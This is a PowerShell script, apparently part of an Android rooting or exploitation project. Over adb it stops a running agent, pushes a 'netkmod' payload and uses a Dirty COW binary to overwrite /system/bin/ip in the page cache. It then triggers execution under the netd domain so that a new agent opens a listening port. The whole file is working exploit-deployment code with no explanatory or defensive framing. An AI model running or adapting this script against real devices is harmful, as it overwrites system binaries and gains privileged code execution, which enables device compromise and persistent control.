# deploy the netkmod agent payload into /system/bin/ip (page cache) and restart the agent
param([string]$Payload = '<WORKDIR>\elev\dirtycow\out\netkmod',
      [int]$OldPort = 23949, [int]$NewPort = 23949)
[Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false)
$adb = '<PLATFORM_TOOLS>\adb.exe'
$env:TEMP = '<WORKDIR>\adblog'; $env:TMP = $env:TEMP
$env:PYTHONIOENCODING = 'utf-8'
$py = 'python'
$nrshell = '<WORKDIR>\elev\dirtycow\nrshell.py'

# 1. stop the previous agent (DIE command) so the port is free
& $adb forward "tcp:$OldPort" "tcp:$OldPort" | Out-Null
& $py -c "import socket,sys; s=socket.create_connection(('127.0.0.1',$OldPort),3); s.sendall(b'\xff\xff\xff\xff'); print('old agent:', s.recv(64)); s.close()" 2>&1
Start-Sleep -Milliseconds 500

# 2. push payload and overwrite /system/bin/ip in the page cache (offset 0 keeps the ELF header)
& $adb push $Payload /data/local/tmp/netkmod 2>&1 | Out-Null
"--- size on device: " + (& $adb shell "ls -l /data/local/tmp/netkmod | cut -d' ' -f4")
& $adb shell "/data/local/tmp/dirtycow /system/bin/ip 0 /data/local/tmp/netkmod 2" 2>&1

# 3. trigger: netd domain executes /system/bin/ip -> new agent
& $adb forward tcp:23948 tcp:23948 | Out-Null
& $adb forward "tcp:$NewPort" "tcp:$NewPort" | Out-Null
$r = & $py $nrshell 127.0.0.1 "/system/bin/ip; sleep 1; getprop sys.nr.kmod; getprop sys.nr.dbg1; getprop sys.nr.dbg2; ps | grep -E 'bin/ip$'" 2>&1
"--- trigger: $r"
$listen = (& $adb shell "netstat -tln 2>/dev/null | grep -E '127.0.0.1:239[4-9][0-9]'") -join ' '
"--- listening: $listen"
if ($r -match 'port=(\d+)') { "NEWPORT=" + $Matches[1] }
